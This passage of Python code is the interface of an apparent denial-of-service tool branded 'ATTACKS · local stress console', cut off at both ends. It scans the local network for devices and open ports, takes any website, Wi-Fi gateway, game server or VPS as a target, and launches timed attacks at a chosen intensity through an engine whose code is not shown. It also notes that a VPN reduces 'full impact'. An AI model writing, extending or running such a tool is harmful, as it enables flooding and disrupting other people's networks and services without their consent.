        return st.index(self.focus) if self.focus in st else 0

    def move_focus(self, d):
        fl = self.steps()
        if self.focus not in fl:
            self.focus = fl[0]
            return
        i = fl.index(self.focus)
        self.focus = fl[(i + d) % len(fl)]

    def advance_step(self):
        fl = self.steps()
        i = self.step_index()
        if i + 1 < len(fl):
            self.focus = fl[i + 1]
            return True
        return False

    def back_step(self):
        fl = self.steps()
        i = self.step_index()
        if i > 0:
            self.focus = fl[i - 1]
            return True
        return False

    def cycle_value(self, key, d):
        opts = OPTS[key]
        cur = getattr(self, key)
        idx = [o[0] for o in opts].index(cur)
        val = opts[(idx + d) % len(opts)][0]
        self._set_value(key, val)

    def _set_value(self, key, val):
        setattr(self, key, val)
        if key == "kind":
            self.scan_state = "idle"
            self.scan_items = []
            self.sel = None
            self.detail = False
            self.detail_item = None
            self.scan_prog = 0.0
            if val == "website":
                if self.ip_auto:
                    self.ip = ""
                    self.ip_text = ""
                self.ip_auto = False
                # pick up the last target that matches the selected address type
                self.ip = self.link_ip if self.addr_type == "link" else self.ip_text
            elif val == "other":
                if self.ip_auto:
                    self.ip = ""
                self.ip_auto = False
                self.addr_type = "ip"
                self.ip = self.ip_text
                self.ip_auto = False
            else:
                self.ip_auto = True
                self.ip = ""
                self.apply_auto()
        elif key == "family" and self.ip_auto:
            self.ip = ""
            self.apply_auto()
        elif key == "addr_type":
            self.detail_item = None
            self.ip = self.link_ip if val == "link" else self.ip_text

    # ── auto detection ─────────────────────────────────────────────────
    def auto_addr(self):
        if self.net_state != "ready":
            return ""
        w = self.net.get("wifi") or {}
        if self.family == "ipv6":
            return self.net.get("gateway_v6_global") or self.net.get("gateway_v6") or ""
        return self.net.get("gateway") or ""

    def apply_auto(self):
        if self.kind != "wifi":
            return
        addr = self.auto_addr()
        if not addr:
            return
        if self.ip_auto or not self.ip:
            self.ip = addr
            self.ip_auto = True

    def begin_detect(self, manual=False):
        if self.net_state == "probing":
            return
        self.net_state = "probing"
        self.net_manual = manual
        self.net_result = None

        def worker():
            try:
                info = detect_network()
            except Exception:
                info = {"ok": False}
            self.net_result = info

        threading.Thread(target=worker, daemon=True, name="qa-detect").start()

    def _resolve_sync(self, text):
        box = {}

        def worker():
            try:
                box["r"] = resolve_host(text)
            except Exception:
                box["r"] = None

        t = threading.Thread(target=worker, daemon=True)
        t.start()
        t.join(3.0)
        return box.get("r")

    # ── address commit ─────────────────────────────────────────────────
    def _commit_ip(self, val):
        """IP Address mode: accept an IP or a hostname, resolve, set family."""
        self.detail_item = None
        self.ip = val
        self.ip_auto = False
        if self.ip and not self.ip_ok():
            res = self._resolve_sync(self.ip)
            if res:
                self.ip = res["ip"]
                self.family = res["family"]
                self.set_message("resolved %s → %s (%s)" % (val, res["ip"], FAM_NAME[res["family"]]))
            else:
                self.set_message("not a valid address or resolvable host")
                self.focus = "address"
                return
        if self.kind in ("website", "other"):
            self.ip_text = self.ip
            self.ip_host = val if (val and val != self.ip) else ""
        if self.kind == "wifi" and self.ip == self.auto_addr() and self.ip:
            self.ip_auto = True
        self.focus = "start" if self.can_start() else "address"

    def _commit_link(self, val):
        """Link mode: pull the host out of the pasted link, resolve it to an IP."""
        self.detail_item = None
        self.link_text = val
        info = parse_link(val)
        if not info:
            self.link_ip = ""
            self.link_host = ""
            self.ip = ""
            self.set_message("invalid link — paste something like https://example.com")
            self.focus = "address"
            return
        host = info["host"]
        res = self._resolve_sync(host)
        if not res:
            self.link_ip = ""
            self.link_host = host
            self.ip = ""
            self.set_message("could not resolve host %s from link" % host)
            self.focus = "address"
            return
        self.link_host = host
        self.link_ip = res["ip"]
        self.ip = res["ip"]
        self.family = res["family"]
        if info.get("port") and str(info["port"]) in dict(OPTS["port"]):
            self.port = str(info["port"])
        self.set_message("link → %s → %s (%s)" % (host, res["ip"], FAM_NAME[res["family"]]))
        self.focus = "start" if self.can_start() else "address"

    # ── deep device scan ───────────────────────────────────────────────
    def begin_device_scan(self):
        if self.dev_state == "probing":
            return
        self.dev_state = "probing"
        self.dev_result = None
        self.dev_t0 = time.time()

        def worker():
            try:
                self.dev_result = deep_scan_local()
            except Exception:
                self.dev_result = {"hosts": [], "gateway": None, "prefix": None}

        threading.Thread(target=worker, daemon=True, name="qa-devscan").start()

    def dev_prog(self):
        if self.dev_state != "probing":
            return 100.0
        return min(95.0, (time.time() - self.dev_t0) / 6.5 * 100.0)

    # ── scan ───────────────────────────────────────────────────────────
    def begin_scan(self):
        if self.scan_state == "scanning":
            return
        self.scan_state = "scanning"
        self.scan_items = []
        self.scan_prog = 0.0
        self.scan_done = False
        self.scan_t0 = time.time()
        self.detail = False
        self.detail_item = None
        if self.kind == "wifi":
            self.scan_dur = 8.0
            self.scan_phase = SCAN_PHASES_WIFI[0]
            self.begin_device_scan()
        else:
            self.scan_dur = 6.8
            self.scan_phase = SCAN_PHASES_WEB[0]

        kind = self.kind

        def worker():
            try:
                if kind == "wifi":
                    items = scan_wifi_deep()
                else:
                    res = deep_scan_local()
                    items = res.get("hosts", [])
                    self.dev_result = res
            except Exception:
                items = []
            self.scan_items = items
            self.scan_done = True

        threading.Thread(target=worker, daemon=True, name="qa-scan").start()

    # ── attack ─────────────────────────────────────────────────────────
    def start_attack(self):
        try:
            target = self.resolve_target()
        except Exception as ex:
            self.set_message("cannot resolve target: %s" % ex)
            return
        if not target:
            self.set_message(self.need_text() or "target not ready")
            return
        host = ""
        if self.kind == "website":
            if self.addr_type == "link" and self.link_host:
                host = self.link_host
            elif self.ip_host:
                host = self.ip_host
        elif self.kind == "other":
            host = self.ip_host or None
        if self.kind == "wifi":
            ssid = self.sel or (self.net.get("wifi") or {}).get("ssid")
        else:
            ssid = None
        r = ENG.start(self.kind, self.attack, self.family, target, ssid=ssid,
                      intensity=self.intensity, duration=int(self.duration),
                      port=int(self.port), host=host or None)
        if not r.get("ok"):
            self.set_message(str(r.get("error", "engine error")))
            return
        self.running = True
        self.detail = False
        self.target_used = target
        self.ssid_used = ssid or ""
        self.host_used = host
        self.status = ENG.status()
        self.last_stage = 0
        self.stage_t0 = time.time()
        self.pps_hist = []
        self.message = ""

    def stop_attack(self):
        if not self.running:
            return
        ENG.stop()
        self.running = False
        self.set_message("attack stopped · lan restored")

    def emergency(self):
        ENG.stop(emergency=True)
        self.running = False
        self.set_message("EMERGENCY STOP · attack killed · network restored")

    def shutdown(self):
        try:
            ENG.stop()
        except Exception:
            pass

    # ── tick ───────────────────────────────────────────────────────────
    def tick(self):
        now = time.time()

        if self.net_state == "probing" and self.net_result is not None:
            info = self.net_result
            self.net_result = None
            if info.get("ok"):
                self.net = info
                self.net_state = "ready"
                self.apply_auto()
                if self.net_manual:
                    self.set_message("network detected: %s · gw %s" % (
                        info.get("ssid") or "wired", info.get("gateway") or "—"))
            else:
                self.net_state = "fail"
                if self.net_manual:
                    self.set_message("no network detected — set address manually")
            self.net_manual = False

        if self.dev_state == "probing" and self.dev_result is not None:
            res = self.dev_result
            self.dev_result = None
            self.devices = res.get("hosts", [])
            self.gw_ip = res.get("gateway")
            self.dev_prefix = res.get("prefix")
            self.dev_state = "ready"

        if self.scan_state == "scanning":
            if self.scan_done:
                self.scan_prog = 100.0
                if self.kind in ("website", "other") and self.dev_result is not None:
                    res = self.dev_result
                    self.dev_result = None
                    self.devices = res.get("hosts", [])
                    self.gw_ip = res.get("gateway")
                    self.dev_prefix = res.get("prefix")
                    self.dev_state = "ready"
                if self.scan_items:
                    self.scan_state = "list"
                    self.scan_i = 0
                else:
                    self.scan_state = "idle"
                    self.set_message("no networks detected" if self.kind == "wifi" else "no local hosts detected")
                    self.scan_prog = 0.0
            else:
                self.scan_prog = min(97.0, (now - self.scan_t0) / self.scan_dur * 100.0)
                phases = SCAN_PHASES_WIFI if self.kind == "wifi" else SCAN_PHASES_WEB
                i = min(len(phases) - 1, int(self.scan_prog / (100.0 / len(phases))))
                self.scan_phase = phases[i]

        if self.running:
            st = ENG.status()
            self.status = st
            stage = int(st.get("stage") or 0)
            if stage != self.last_stage:
                self.last_stage = stage
                self.stage_t0 = now
            pps = int(st.get("stats", {}).get("pps", 0) or 0)
            self.pps_hist.append(pps)
            if len(self.pps_hist) > 44:
                self.pps_hist = self.pps_hist[-44:]
            if not st.get("running"):
                self.running = False
                if st.get("reason") == "duration":
                    self.set_message("duration reached · attack ended · lan restored")
                else:
                    self.set_message("engine stopped · lan restored")

    def frac(self, i):
        if i == 4:
            return 0.78 + 0.22 * (0.5 + 0.5 * math.sin(time.time() * 5))
        exp = {1: 3.4, 2: 2.4, 3: 2.4}.get(i, 2.0)
        return min(0.97, (time.time() - self.stage_t0) / exp)

    # ── keys ───────────────────────────────────────────────────────────
    def on_key(self, k):
        if k == "ctrlc":
            if self.running:
                self.emergency()
                return True
            return False

        if self.help:
            self.help = False
            return True

        if self.running:
            if k == "backspace":
                self.stop_attack()
            elif k == "esc":
                self.emergency()
            return True

        if self.dd_open:
            key = self.dd_open
            n = len(OPTS[key])
            if k == "up":
                self.dd_idx = (self.dd_idx - 1) % n
            elif k == "down":
                self.dd_idx = (self.dd_idx + 1) % n
            elif k == "enter":
                self._set_value(key, OPTS[key][self.dd_idx][0])
                self.dd_open = None
            elif k == "esc":
                self.dd_open = None
            return True

        if self.editing:
            if isinstance(k, tuple) and k[0] == "char":
                c = k[1]
                link = self.kind == "website" and self.addr_type == "link"
                lim = 180 if link else 64
                if (c.isalnum() or c in ".-:/?&=_%~#+@[]") and len(self.edit_buf) < lim:
                    self.edit_buf += c
            elif k == "backspace":
                self.edit_buf = self.edit_buf[:-1]
            elif k == "enter":
                val = self.edit_buf.strip()
                self.editing = False
                if self.kind == "website" and self.addr_type == "link":
                    self._commit_link(val)
                else:
                    self._commit_ip(val)
            elif k == "esc":
                self.editing = False
                self.edit_buf = ""
            return True

        # ── detail / selection profile view
        if self.detail:
            if k == "enter":
                if self.can_start():
                    self.start_attack()
                else:
                    self.set_message(self.need_text() or "target not ready")
            elif k == "esc":
                self.detail = False
            elif isinstance(k, tuple) and k[0] == "char" and k[1].lower() == "r":
                if self.kind == "wifi":
                    self.begin_device_scan()
            return True

        # ── scan result list
        if self.scan_state == "list":
            n = len(self.scan_items)
            if k == "up":
                self.scan_i = (self.scan_i - 1) % n
            elif k == "down":
                self.scan_i = (self.scan_i + 1) % n
            elif k == "enter":
                it = self.scan_items[self.scan_i]
                if self.kind == "wifi":
                    self.sel = it["name"]
                else:
                    self.sel = it["ip"]
                    self.ip = it["ip"]
                    self.ip_auto = False
                    self.family = "ipv4"
                    self.addr_type = "ip"
                    self.ip_text = it["ip"]
                    self.ip_host = ""
                self.detail_item = it
                self.scan_state = "picked"
                self.detail = True
                if self.kind == "wifi" and self.dev_state != "ready":
                    self.begin_device_scan()
            elif k == "esc":
                self.scan_state = "picked" if self.sel else "idle"
            return True

        # ── normal navigation
        if isinstance(k, tuple) and k[0] == "char":
            c = k[1].lower()
            if c == "r":
                self.begin_detect(manual=True)
                return True
            if c == "?":
                self.help = True
                return True

        fl = self.steps()
        if self.focus not in fl:
            self.focus = fl[0]

        if k == "esc":
            if self.back_step():
                return True
            return False

        if k == "up":
            if self.focus in OPTS:
                self.cycle_value(self.focus, -1)
            else:
                self.move_focus(-1)
        elif k == "down":
            if self.focus in OPTS:
                self.cycle_value(self.focus, 1)
            else:
                self.move_focus(1)
        elif k in ("left", "right"):
            d = -1 if k == "left" else 1
            if self.focus in OPTS:
                self.cycle_value(self.focus, d)
            elif self.focus == "address":
                self.editing = True
                self.edit_buf = self._addr_edit_value()
            elif self.focus == "scan":
                self.begin_scan()
        elif k == "enter":
            if self.focus in OPTS:
                # the option is live (changed with ↑↓ / ←→) — ENTER confirms it
                # and the question disappears, replaced by the next step
                self.advance_step()
            elif self.focus == "address":
                self.editing = True
                self.edit_buf = self._addr_edit_value()
            elif self.focus == "scan":
                self.begin_scan()
            elif self.focus == "start":
                self.start_attack()
        elif k == "backspace":
            if self.focus == "address":
                if self.kind == "website" and self.addr_type == "link":
                    if self.link_text or self.link_ip:
                        self.link_text = ""
                        self.link_ip = ""
                        self.link_host = ""
                        self.ip = ""
                elif self.ip:
                    self.ip = ""
                    self.ip_auto = False
                    if self.kind in ("website", "other"):
                        self.ip_text = ""
        return True


# ── rendering ────────────────────────────────────────────────────────────────
def fld(text, focused, width=FIELD_W, arrow=True):
    tail = 2 if arrow else 0
    pad_n = max(0, width - 1 - len(text) - tail)
    inner = " " + text + " " * pad_n + ("▾ " if arrow else "")
    if focused:
        return Y + "[" + RST + W + inner + RST + Y + "]" + RST
    return DIM + "[" + inner + "]" + RST


def form_row(focused, label, field_str):
    m = (R + "▸" + RST) if focused else " "
    lab = (W if focused else DIM) + label.ljust(10) + RST
    return "  " + m + " " + lab + " " + field_str


def header_lines(app, width):
    L = [""]
    logo = app.logo if width >= LOGO_WIDTH + 4 else app.banner
    for ln in logo:
        L.append(center(R + B + ln + RST, width))
    L.append(center(R + B + "━━━  A T T A C K S  ━━━" + RST, width))
    L.append(center(GREEN + B + "MADE BY AAYUSH" + RST, width))
    L.append(center(DIM + "local stress console  ·  v2.1" + RST, width))
    L.append("  " + DIM + "─" * max(10, width - 4) + RST)
    return L


def _crumb_value(app, key):
    if key == "address":
        if app.kind == "website":
            if app.addr_type == "link":
                return app.link_host or app.link_ip or "-"
            return app.ip_host or app.ip or "-"
        if app.kind == "other":
            return app.ip_host or app.ip or "-"
        return app.sel or app.ip or "-"
    if key == "scan":
        return "done" if app.scan_state in ("list", "picked") else ""
    if key in OPTS:
        return dict(OPTS[key])[getattr(app, key)]
    return ""


def _breadcrumb(app, width):
    steps = app.steps()
    if app.focus not in steps:
        return ""
    idx = steps.index(app.focus)
    parts = []
    for key in steps[:idx]:
        val = _crumb_value(app, key)
        if not val:
            continue
        if key in OPTS:
            nm = {"addr_type": "Address type"}.get(key, LABELS[key].title())
            parts.append(DIM + nm + " " + RST + Y + val + RST)
        elif key == "address":
            parts.append(DIM + "Target " + RST + Y + val + RST)
        elif key == "scan":
            parts.append(DIM + "Scan " + RST + Y + val + RST)
    sep = DIM + "  ›  " + RST
    while parts:
        line = sep.join(parts)
        if vlen(line) <= width:
            return line
        parts.pop(0)
    return ""


def addr_hint_text(app):
    link_mode = app.kind == "website" and app.addr_type == "link"
    suffix = ""
    if app.kind == "wifi":
        if app.sel and app.ip_auto and app.ip:
            suffix = "selected: " + app.sel + " — target is the segment gateway"
        elif app.ip_auto and app.ip and app.net_state == "ready":
            suffix = "auto — gateway of " + (app.net.get("ssid") or "network")
        elif app.sel:
            suffix = "optional — scan target selected"
        elif not app.ip:
            suffix = "optional with local scan"
    elif link_mode:
        if app.link_ip:
            suffix = "link → %s (%s)" % (app.link_ip, app.link_host)
        elif app.link_text:
            suffix = "not resolved — edit the link to retry"
        else:
            suffix = "paste a link — ip extracted automatically"
    else:
        if app.ip:
            suffix = "ip or hostname  ·  DNS resolved"
        elif app.kind == "other":
            suffix = "ip or hostname - any device, server, game server, VPS"
        else:
            suffix = "ip or hostname"
    return DIM + suffix + RST if suffix else ""


def detected_lines(app, width):
    if app.net_state == "probing":
        dots = "." * (1 + int(time.time() * 3) % 3)
        return ["  " + Y + "◌ NET " + RST + DIM + "probing network" + dots + RST]
    if app.net_state == "ready":
        n = app.net
        w = n.get("wifi") or {}
        ssid = n.get("ssid") or w.get("ssid") or "wired / unknown"
        gw = n.get("gateway") or "—"
        v6 = n.get("gateway_v6_global") or n.get("gateway_v6") or ""
        parts = [Y + "◆ " + RST + W + ssid + RST,
                 DIM + "gw " + RST + Y + gw + RST]
        if v6:
            parts.append(DIM + "v6 " + RST + W + v6 + RST)
        tail = DIM + "  [R]" + RST
        line = "  " + (DIM + "  ·  " + RST).join(parts)
        if n.get("name"):
            cand = line + DIM + "  ·  " + RST + DIM + n["name"] + RST + tail
            if vlen(cand) <= width:
                line = cand
            else:
                line += tail
        else:
            line += tail
        out = [line]
        if w and w.get("state", "").lower() == "connected":
            wparts = []
            if w.get("band"):
                wparts.append(w["band"] + (" ch " + w["channel"] if w.get("channel") else ""))
            if w.get("auth"):
                wparts.append(w["auth"].replace("-Personal", ""))
            if w.get("cipher"):
                wparts.append(w["cipher"])
            if w.get("signal"):
                wparts.append(w["signal"] + " signal")
            if w.get("rx"):
                wparts.append("rx " + w["rx"] + " / tx " + (w.get("tx") or "?") + " Mbps")
            if wparts:
                out.append("  " + DIM + "wifi  " + RST + DIM + " · ".join(wparts) + RST)
        if n.get("vpn"):
            out.append("  " + Y + "vpn   " + RST + Y + str(n["vpn"]) +
                       " active - outbound traffic exits the tunnel, disconnect it for full impact" + RST)
        if n.get("public_ip"):
            geo = n.get("geo") or ""
            out.append("  " + DIM + "pub   " + RST + W + str(n["public_ip"]) + RST +
                       (DIM + "  ·  " + RST + W + geo + RST if geo else ""))
        return out
    if app.net_state == "fail":
        return ["  " + DIM + "◇ NET  none detected — enter address manually   [R]" + RST]
    return ["  " + DIM + "◇ NET  waiting for detect…   [R]" + RST]


def render_devices(app, width, max_rows=9, title="DEVICES ON SEGMENT"):
    L = []
    if app.dev_state == "probing":
        prog = app.dev_prog()
        bw = 16
        fill = int(round(bw * prog / 100.0))
        bar = Y + "█" * fill + RST + DIM + "░" * (bw - fill) + RST
        L.append("  " + DIM + "DEVICES  " + RST + bar + " " + W + "%3d%%" % int(prog) + RST +
                 "  " + DIM + "arp · names · vendors · ports · ssdp · ipv6" + RST)
        return L
    if app.dev_state == "ready":
        devs = app.devices or []
        L.append("  " + DIM + title + "  " + RST + W + str(len(devs)) + RST +
                 DIM + " seen · " + (app.dev_prefix or "") + " · [R] rescan" + RST)
        if not devs:
            L.append("  " + DIM + "no other devices answered ARP" + RST)
            return L
        show_vendor = width >= 98
        hdr = "  " + DIM + "IP".ljust(17) + "MAC".ljust(19)
        if show_vendor:
            hdr += "VENDOR".ljust(13)
        hdr += "NAME".ljust(20) + "PORTS" + RST
        L.append(hdr)
        for h in devs[:max_rows]:
            name = h.get("name") or ""
            if h.get("label") == "Gateway":
                name = (name + " (gw)") if name else "Gateway (gw)"
            elif not name:
                name = h.get("model") or h.get("label") or ""
            ports = ",".join(map(str, h.get("ports", []))) or "—"
            row = "  " + W + h["ip"].ljust(16) + RST + DIM + (h.get("mac") or "").ljust(18) + RST
            if show_vendor:
                row += DIM + (h.get("vendor") or "—")[:11].ljust(12) + RST
            row += W + name[:18].ljust(19) + RST + Y + ports + RST
            L.append(row)
        if len(devs) > max_rows:
            L.append("  " + DIM + "… +%d more" % (len(devs) - max_rows) + RST)
        return L
    L.append("  " + DIM + "DEVICES  (not scanned — press R)" + RST)
    return L


def render_setup(app, width):
    L = header_lines(app, width)
    for dl in detected_lines(app, width):
        L.append(center(dl.strip(), width))
    L.append("")

    steps = app.steps()
    if app.focus not in steps:
        app.focus = steps[0]
    idx = steps.index(app.focus)
    focus = app.focus
    total = len(steps)

    # trail of answers already confirmed (the completed questions)
    crumb = _breadcrumb(app, width - 4)
    if crumb:
        L.append(center(crumb, width))
        L.append("")

    L.append(center(DIM + ("STEP %02d / %02d" % (idx + 1, total)) + RST, width))
    title = STEP_TITLES.get(focus, focus.upper())
    if focus == "address" and app.kind == "website" and app.addr_type == "link":
        title = "PASTE LINK"
    if focus == "address" and app.kind == "other":
        title = "ENTER TARGET IP"
    L.append(center(R + B + title + RST, width))
    L.append("")

    if focus in OPTS:
        key = focus
        for val, lab in OPTS[key]:
            if val == getattr(app, key):
                L.append(center(REV_Y + ("  ●  " + lab).ljust(26) + RST, width))
            else:
                L.append(center(DIM + "  ○  " + lab + RST, width))
        L.append("")
        tail = "   ·   ESC back" if idx > 0 else ""
        L.append(center(DIM + "↑ ↓  change   ·   ENTER confirm" + tail + RST, width))

    elif focus == "address":
        link_mode = app.kind == "website" and app.addr_type == "link"
        if link_mode:
            shown = (app.edit_buf + "▌") if app.editing else (app.link_text or "")
            sub = "PASTE LINK"
        else:
            shown = (app.edit_buf + "▌") if app.editing else app.ip
            sub = ("IP OR HOSTNAME" if app.kind == "website"
                   else ("ANY DEVICE · SERVER · GAME SERVER · VPS" if app.kind == "other"
                         else "GATEWAY / ADDRESS"))
        L.append(center(DIM + sub + RST, width))
        fw = 46
        if len(shown) > fw - 2:
            shown = shown[:fw - 3] + "…"
        inner = " " + shown
        pad = max(0, fw - len(inner))
        fstr = Y + "[" + RST + W + inner + " " * pad + RST + Y + "]" + RST
        L.append(center(fstr, width))
        hint = addr_hint_text(app)
        if hint:
            L.append(center(hint, width))
        L.append("")
        if app.editing:
            L.append(center(DIM + "type   ·   ENTER confirm   ·   ESC cancel" + RST, width))
        else:
            L.append(center(DIM + "ENTER  edit   ·   ↑ ↓  steps" + RST, width))

    elif focus == "scan":
        L.append(center(DIM + ("discover networks & devices near you" if app.kind == "wifi"
                               else "deep scan of the local segment") + RST, width))
        L.append("")
        if app.scan_state == "scanning":
            L.append(center(DIM + "  ▶  SCANNING…  " + RST, width))
            bw = 28
            fill = int(round(bw * app.scan_prog / 100.0))
            bar = Y + "█" * fill + RST + DIM + "░" * (bw - fill) + RST
            L.append("")
            L.append(center(bar + "  " + W + "%3d%%" % int(app.scan_prog) + RST, width))
            L.append(center(DIM + app.scan_phase + RST, width))
        else:
            L.append(center(REV_Y + "  ▶  RUN SCAN LOCALLY  " + RST, width))
        if app.scan_state == "list":
            items = app.scan_items
            win = 8
            start = max(0, min(app.scan_i - win // 2, max(0, len(items) - win)))
            end = min(len(items), start + win)
            L.append("")
            for i2 in range(start, end):
                it = items[i2]
                if app.kind == "wifi":
                    b = it.get("bssids") or []
                    first = b[0] if b else {}
                    meta = ""
                    if first.get("band"):
                        meta += " · " + first["band"]
                    if first.get("channel"):
                        meta += " ch" + str(first["channel"])
                    if len(b) > 1:
                        meta += " +%d" % (len(b) - 1)
                    txt = "%s  ·  %d%%  %s%s" % (it["name"], it.get("signal", 0), it.get("auth", ""), meta)
                else:
                    txt = it["ip"]
                    if it.get("name"):
                        txt += "  ·  " + it["name"]
                    elif it.get("label"):
                        txt += "  ·  " + it["label"]
                    if it.get("vendor"):
                        txt += " · " + it["vendor"]
                    if it.get("ports"):
                        txt += "  :" + ",".join(map(str, it["ports"][:4]))
                if i2 == app.scan_i:
                    L.append(center(REV_Y + " ● " + txt[:max(10, width - 10)] + RST, width))
                else:
                    L.append(center(DIM + "   " + RST + W + txt[:max(10, width - 10)] + RST, width))
            L.append("")
            L.append(center(DIM + "↑ ↓ choose   ·   ENTER open profile   ·   ESC back" + RST, width))
        elif app.scan_state == "picked" and app.sel:
            L.append("")
            L.append(center(Y + "● " + app.sel + RST + DIM + "  selected" + RST, width))
            L.append(center(DIM + "ENTER open profile / rescan   ·   ↑ ↓ next step" + RST, width))
        else:
            L.append("")
            L.append(center(DIM + "ENTER  run scan   ·   ↑ ↓  skip / next   ·   ESC  back" + RST, width))

    elif focus == "start":
        summary = []
        if app.kind == "wifi":
            summary.append(("TARGET", "Wi-Fi"))
            summary.append(("NETWORK", app.sel or (app.net.get("wifi") or {}).get("ssid") or "auto"))
            summary.append(("GATEWAY", app.ip or "—"))
        elif app.kind == "other":
            summary.append(("TARGET", "Other (any IP)"))
            summary.append(("HOST", app.ip_host or app.ip or "-"))
            summary.append(("IP", app.ip or "-"))
            summary.append(("SCOPE", "all service + game ports"))
        else:
            summary.append(("TARGET", "Website"))
            if app.addr_type == "link":
                host_txt = app.link_host or app.link_text or "-"
                summary.append(("LINK", host_txt))
            else:
                summary.append(("HOST", app.ip_host or app.ip or "-"))
            summary.append(("IP", app.ip or "-"))
        summary.append(("MODE", "%s  ·  %s  ·  %s" % (
            ATK_NAME[app.attack], FAM_NAME[app.family], INT_NAME[app.intensity])))
        if app.kind == "website":
            summary.append(("PORT", dict(OPTS["port"])[app.port]))
        summary.append(("DURATION", dict(OPTS["duration"])[app.duration]))
        rows_s = [DIM + k2.ljust(9) + RST + "  " + W + v2 + RST for k2, v2 in summary]
        bw2 = max(vlen(r) for r in rows_s)
        pre = " " * max(0, (width - bw2) // 2)
        for r in rows_s:
            L.append(pre + r)
        L.append("")
        if app.can_start():
            label = "  ▶  LAUNCH %s ATTACK  " % ATK_NAME[app.attack].upper()
            L.append(center(REV_R + B + label + RST, width))
            L.append("")
            L.append(center(DIM + "ENTER launch   ·   ↑ previous step   ·   ESC back" + RST, width))
        else:
            L.append(center(Y + (app.need_text() or "target not ready") + RST, width))
            L.append("")
            L.append(center(DIM + "ESC back   ·   ↑ previous steps" + RST, width))

    if app.message and time.time() < app.msg_until:
        L.append("")
        L.append(center(R + "! " + app.message + RST, width))
    return L


def render_detail(app, width, max_dev=8):
    it = app.detail_item or {}
    L = [""]
    L.append(center(R + B + "SELECTION PROFILE" + RST, width))
    L.append(center(Y + ("WIFI NETWORK" if app.kind == "wifi" else "HOST DOSSIER") + RST, width))
    L.append("  " + DIM + "─" * max(10, width - 4) + RST)

    if app.kind == "wifi":
        sig = it.get("signal", 0)
        bss = it.get("bssids") or []
        best = bss[0] if bss else {}
        L.append("  " + DIM + "SSID        " + RST + W + B + str(it.get("name", "")) + RST +
                 (DIM + "  (hidden)" + RST if it.get("hidden") else ""))
        L.append("  " + DIM + "SECURITY    " + RST + W + (it.get("auth") or "—") + RST +
                 DIM + "  ·  cipher " + RST + W + (it.get("encryption") or "—") + RST +
                 DIM + "  ·  best signal " + RST + Y + str(sig) + "%" + RST +
                 (DIM + "  ·  " + RST + W + str(best.get("radio") or "—") + RST if best.get("radio") else ""))
        for i, b in enumerate(bss[:6]):
            L.append("  " + DIM + ("AP BSSID %d  " % (i + 1)) + RST + W + b.get("bssid", "") + RST +
                     DIM + "  ·  " + RST + W + (b.get("band") or "—") + RST +
                     DIM + " ch " + RST + W + str(b.get("channel") or "—") + RST +
                     DIM + "  ·  " + RST + Y + str(b.get("signal", 0)) + "%" + RST +
                     (DIM + "  ·  " + RST + W + (b.get("radio") or "") + RST if b.get("radio") else ""))
        if len(bss) > 6:
            L.append("  " + DIM + "… +%d more BSSIDs" % (len(bss) - 6) + RST)
        L.append("")
        L.extend(render_devices(app, width, max_rows=max_dev))
    else:
        h = it
        L.append("  " + DIM + "ADDRESS     " + RST + Y + B + str(h.get("ip", "")) + RST +
                 DIM + "   " + RST + W + str(h.get("label", "LAN Host")) + RST)
        L.append("  " + DIM + "MAC         " + RST + W + (h.get("mac") or "—") + RST +
                 DIM + "   vendor " + RST + W + (h.get("vendor") or "—") + RST)
        nm = h.get("name") or ""
        L.append("  " + DIM + "NAME        " + RST + W + (nm or "—") + RST +
                 (DIM + "   model " + RST + W + h["model"] + RST if h.get("model") else ""))
        v6 = h.get("ipv6") or []
        L.append("  " + DIM + "IPV6        " + RST + W + (", ".join(v6) if v6 else "—") + RST)
        pts = h.get("ports") or []
        L.append("  " + DIM + "OPEN PORTS  " + RST + (Y + " ".join(map(str, pts)) + RST if pts else DIM + "none found" + RST))
        if h.get("server"):
            L.append("  " + DIM + "HTTP SERVER " + RST + W + str(h["server"]) + RST)
        if h.get("kind"):
            L.append("  " + DIM + "DEVICE KIND " + RST + W + str(h["kind"]) + RST)
        svcs = h.get("services") or []
        if svcs:
            L.append("  " + DIM + "SERVICES    " + RST + W + " · ".join(svcs[:4]) + RST)
        exp = h.get("exposed") or []
        if exp:
            L.append("  " + DIM + "ATTENTION   " + RST + Y + " · ".join(exp[:4]) + RST)
        L.append("")
        L.append("  " + DIM + "ATTACK TARGET  " + RST + Y + str(h.get("ip", "")) + RST +
                 DIM + "  ·  " + RST + W + ATK_NAME[app.attack] + " " + KIND_NAME[app.kind] + RST)

    L.append("")
    if app.can_start():
        label = "[ Enter to Start %s Attack ]" % ATK_NAME[app.attack]
        L.append(center(REV_Y + " " + label + " " + RST, width))
    else:
        L.append(center(DIM + (app.need_text() or "target not ready") + RST, width))
    hint = "  " + DIM + ("ENTER start   ·   ESC back   ·   R rescan devices" if app.kind == "wifi"
                         else "ENTER start   ·   ESC back") + RST
    L.append(hint)
    if app.message and time.time() < app.msg_until:
        L.append("")
        L.append("  " + R + "! " + app.message + RST)
    return L


def render_ops(app, width):
    st = app.status or {}
    stage = int(st.get("stage") or 0)
    atk = ATK_NAME[app.attack]
    inten = INT_NAME.get(st.get("intensity") or app.intensity, "MEDIUM")
    dur = int(st.get("duration") or 0)

    L = [""]
    L.append(center(R + "● " + RST + B + W + "ATTACK IN PROGRESS" + RST, width))
    L.append(center(Y + B + "%s · %s · %s · %s" % (KIND_NAME[app.kind], app.attack.upper(),
                                                   app.family.upper(), inten) + RST, width))
    L.append("")

    if app.kind == "wifi":
        tgt = "  " + W + (app.ssid_used or "") + RST + R + "  →  " + RST + Y + app.target_used + RST
    else:
        pt = int(st.get("port") or 0)
        tgt = "  " + Y + app.target_used + RST
        if getattr(app, "host_used", ""):
            tgt += DIM + "  ·  " + RST + W + app.host_used + RST
        if pt:
            tgt += DIM + "  ·  port " + RST + W + str(pt) + RST
        elif app.kind == "other":
            tgt += DIM + "  ·  all ports" + RST
        else:
            tgt += DIM + "  ·  ports 80 / 443" + RST
    L.append(center(tgt.strip(), width))
    L.append("  " + DIM + "─" * max(10, width - 4) + RST)
    L.append("")

    if app.kind == "wifi":
        names = STAGES_WIFI
    elif app.kind == "other":
        names = STAGES_OTHER
    else:
        names = STAGES_WEB
    bw = 18
    for i in range(1, 5):
        nm = names[i - 1] or ("%s ACTIVE" % atk.upper())
        if i < stage:
            bar = Y + "█" * bw + RST
            stat = Y + "DONE" + RST
            num = Y + "%02d" % i + RST
        elif i == stage:
            f = app.frac(i)
            fill = max(1, int(round(bw * f)))
            if i == 4:
                col = R if int(time.time() * 4) % 2 == 0 else Y
            else:
                col = R
            bar = col + "█" * fill + RST + DIM + "░" * (bw - fill) + RST
            stat = R + "RUNNING" + RST
